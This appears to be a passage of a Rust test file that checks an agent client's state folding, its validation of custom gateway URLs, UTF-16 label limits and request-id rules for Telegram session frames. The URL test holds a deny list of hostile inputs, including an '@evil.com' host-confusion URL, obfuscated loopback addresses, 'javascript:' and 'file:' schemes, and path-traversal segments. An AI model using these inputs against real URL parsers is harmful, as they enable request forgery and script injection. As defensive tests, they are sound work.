            "hooks": {"type":"hooks","clients":[{"id":"gemini-cli","state":"connected","mechanism":"artifact","detail":null},{"id":"evil","state":"connected","mechanism":"artifact"}]},
        });
        let view = fold_direct(&out).expect("folds");
        assert_eq!(view["agentsRuntime"], "ok");
        let ids: Vec<&str> = view["directAgents"].as_array().unwrap().iter().map(|a| a["id"].as_str().unwrap()).collect();
        assert_eq!(ids, ["claude-code", "codex", "pi"], "unknown ids and duplicates dropped");
        assert_eq!(view["directAgents"][0]["plan_hash"], H);
        assert_eq!(view["directAgents"][1]["state"], "connected");
        assert_eq!(view["directHooks"].as_array().unwrap().len(), 1);
        // never the engine's own keys: the daemon's pushed state must not be able to overwrite these
        assert!(view.get("agents").is_none() && view.get("hooks").is_none());
    }

    #[test]
    fn fold_direct_keeps_the_k_f_reason_of_a_retired_pi_row_and_offers_no_plan() {
        // K3-09 M1b: the Pi row's reason (AC-08/K-F) is part of the closed detail set, so a row folded from ANY
        // source keeps it; it is a state without a button, so no plan hash or summary can ride along.
        let out = json!({
            "agents": {"type":"agents","agents":[{"id":"pi","state":"unavailable","backup":false,"detail":"legacy_pi_extension_off","plan_hash":H,"summary":"Adds the Abito hooks to ~/.pi/agent/extensions."}]},
            "hooks": {"type":"hooks","clients":[]},
        });
        let view = fold_direct(&out).expect("folds");
        assert_eq!(view["directAgents"][0]["detail"], "legacy_pi_extension_off");
        assert!(view["directAgents"][0]["plan_hash"].is_null(), "an unavailable row never carries a plan: {}", view["directAgents"][0]);
    }

    #[test]
    fn fold_direct_refuses_garbage_instead_of_inventing_state() {
        for bad in [json!(null), json!({}), json!({"agents":{"type":"agents"},"hooks":{"type":"hooks","clients":[]}}), json!({"error":"failed"}), json!({"agents":"x","hooks":"y"})] {
            assert!(fold_direct(&bad).is_none(), "{bad}");
        }
    }
}

#[test]
fn custom_gateway_frames_are_validated_like_the_daemon() {
    let urls_bad = ["http://gateway.example/v1", "http://localhost:4000/v1", "http://192.168.1.2/v1", "http://127.1/v1", "http://2130706433/v1",
        "http://0x7f000001/v1", "ftp://gateway.example/v1", "javascript:alert(1)", "file:///tmp/a", "https://user:pw@gateway.example/v1",
        "https://gateway.example/v1?key=x", "https://gateway.example/v1#x", "https://gateway.example/%2e%2e/v1", "https://gateway.example/a/../v1",
        "https://gateway.example/./v1", "https://exam ple.com/v1", "https://gateway.example\\@evil.com/v1", "https://éxample.com/v1",
        "https://gateway.example:0/v1", "https://gateway.example:65536/v1", "https:///v1", "", "https://gateway.example/v1/ x", "http://127.0.0.1:99999/v1"];
    for url in urls_bad {
        assert!(parse_ui_command(&json!({"action":"custom_account_create","label":"x","baseUrl":url})).is_err(), "create {url}");
        assert!(parse_ui_command(&json!({"action":"custom_endpoint_set","accountId":"gw","baseUrl":url})).is_err(), "endpoint {url}");
    }
    // Accepted by the daemon's validateCustomBaseUrl as well (checked with node while writing this test).
    for url in ["https://gateway.example/v1", "http://127.0.0.1:4000/v1", "http://[::1]:4000", "https://gateway.example/", "https://Gateway.Example:443/v1/", "http://127.0.0.1", "https://1.2.3.4/v1", "https://[2001:db8::1]/v1"] {
        assert!(parse_ui_command(&json!({"action":"custom_account_create","label":"x","baseUrl":url})).is_ok(), "{url}");
    }
    for bad in [json!({"action":"custom_account_create","label":"","baseUrl":"https://g.example/v1"}), json!({"action":"custom_account_create","label":"x\ny","baseUrl":"https://g.example/v1"}),
        json!({"action":"custom_account_create","label":"x","baseUrl":"https://g.example/v1","apiKey":"sk-secret"}),
        json!({"action":"custom_account_create","label":"x","baseUrl":"https://g.example/v1","accountId":"gw"}),
        json!({"action":"custom_account_create","label":"x"}), json!({"action":"custom_endpoint_set","accountId":"../x","baseUrl":"https://g.example/v1"}),
        json!({"action":"custom_endpoint_set","baseUrl":"https://g.example/v1"}), json!({"action":"custom_models_refresh","accountId":"A B"}),
        json!({"action":"custom_models_refresh"}), json!({"action":"custom_models_refresh","accountId":"gw","extra":1})] {
        assert!(parse_ui_command(&bad).is_err(), "must refuse {bad}");
    }
}

#[test]
fn labels_are_measured_in_utf16_units_like_the_daemon() {
    // The daemon counts JS string length (UTF-16 units): 40 emoji = 80 units (ok), 41 = 82 (refused).
    let frame = |label: String| json!({"action":"custom_account_create","label":label,"baseUrl":"https://g.example/v1"});
    assert!(parse_ui_command(&frame("\u{1F600}".repeat(40))).is_ok());
    assert!(parse_ui_command(&frame("\u{1F600}".repeat(41))).is_err());
    assert!(parse_ui_command(&json!({"action":"account_create","provider":"p","label":"\u{1F600}".repeat(41)})).is_err());
    assert!(parse_ui_command(&frame("a".repeat(80))).is_ok());
    assert!(parse_ui_command(&frame("a".repeat(81))).is_err());
}

// ---- R29: the request id the engine echoes (README «R29 reqId contract») -------------------------------------------

const SESSION_CANARY: &str = "AQAAAAAabcdef0123456789+/base64sessionstring==";

/// The engine's own rule, spelled as the engine spells it: 1–64 UTF-16 code units, each `0x20`–`0x7E`, decided by a
/// char-code loop — never trimmed, never a regex, spaces allowed, LF/CR/NUL/TAB refused.
#[test]
fn the_req_id_rule_is_exactly_the_engines_own() {
    for ok in ["a", "s-1", "koda-0123abcd-7", "with spaces are fine", &"x".repeat(64), " ", "~", "!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}"] {
        assert!(req_id_ok(ok), "{ok:?}");
    }
    for bad in ["", &"x".repeat(65), "line\nfeed", "carriage\rreturn", "nul\0byte", "tab\there", "ñ", "é", "\u{7f}", "\u{1f}", "zero\u{200b}width"] {
        assert!(!req_id_ok(bad), "{bad:?}");
    }
    // nothing is ever trimmed: the spaces ARE characters of the id
    assert!(req_id_ok("  padded  "));
}

/// The id travels ONLY on the verbs the engine accepts it on, and an off-contract id is never sent: the frame stays
/// byte-identical to what the engine got before R29, so an engine without the field answers exactly as it did.
#[test]
fn a_req_id_travels_only_on_the_verbs_that_accept_it() {
    let id = SecretId::telegram_session();
    assert_eq!(id.status_line(), "{\"type\":\"secret_status\",\"scope\":\"telegram\",\"name\":\"session\"}\n");
    assert_eq!(
        id.status_line_with(Some("s-1")),
        "{\"type\":\"secret_status\",\"scope\":\"telegram\",\"name\":\"session\",\"reqId\":\"s-1\"}\n"
    );
    let session = SecretValue::new(SESSION_CANARY).expect("a carriable value");
    let restore = |req_id: Option<&str>| restore_line_with(20405128, "8f3c1d9ae2b74c05d61fa8b3c0e7d294", &session, req_id);
    assert_eq!(
        restore(Some("r-1")).expect("a carriable triple"),
        format!("{{\"type\":\"telegram_session_restore\",\"apiId\":20405128,\"apiHash\":\"8f3c1d9ae2b74c05d61fa8b3c0e7d294\",\"session\":\"{SESSION_CANARY}\",\"reqId\":\"r-1\"}}\n")
    );
    // MISSING reqId: byte-identical to before R29
    assert_eq!(
        restore(None).expect("a carriable triple"),
        format!("{{\"type\":\"telegram_session_restore\",\"apiId\":20405128,\"apiHash\":\"8f3c1d9ae2b74c05d61fa8b3c0e7d294\",\"session\":\"{SESSION_CANARY}\"}}\n")
    );
    // MISSING reqId: byte-identical to before R29 — including through the no-argument builders every older caller uses
    assert_eq!(id.status_line(), id.status_line_with(None));
    assert_eq!(
        restore(None).expect("a carriable triple"),
        restore_line(20405128, "8f3c1d9ae2b74c05d61fa8b3c0e7d294", &session).expect("a carriable triple")
    );
    // an off-contract id never reaches the wire (the engine would refuse the WHOLE frame)
    for bad in [String::new(), "x".repeat(65), "ñ".to_owned(), "a\nb".to_owned()] {
        assert_eq!(id.status_line_with(Some(&bad)), id.status_line(), "{bad:?}");
        assert_eq!(restore(Some(&bad)), restore(None), "{bad:?}");
    }
    // the closed verb list is the contract's, and a verb OUTSIDE it never gets the field
    assert_eq!(REQ_ID_VERBS.len(), 9);
    for verb in REQ_ID_VERBS {
        assert_eq!(req_id_field(verb, Some("koda-1-1")), ",\"reqId\":\"koda-1-1\"", "{verb}");
    }
    for verb in ["status", "send", "steer", "upload", "agents_list", "hooks_result", "settings_get"] {
        assert_eq!(req_id_field(verb, Some("koda-1-1")), "", "{verb}");
    }
}
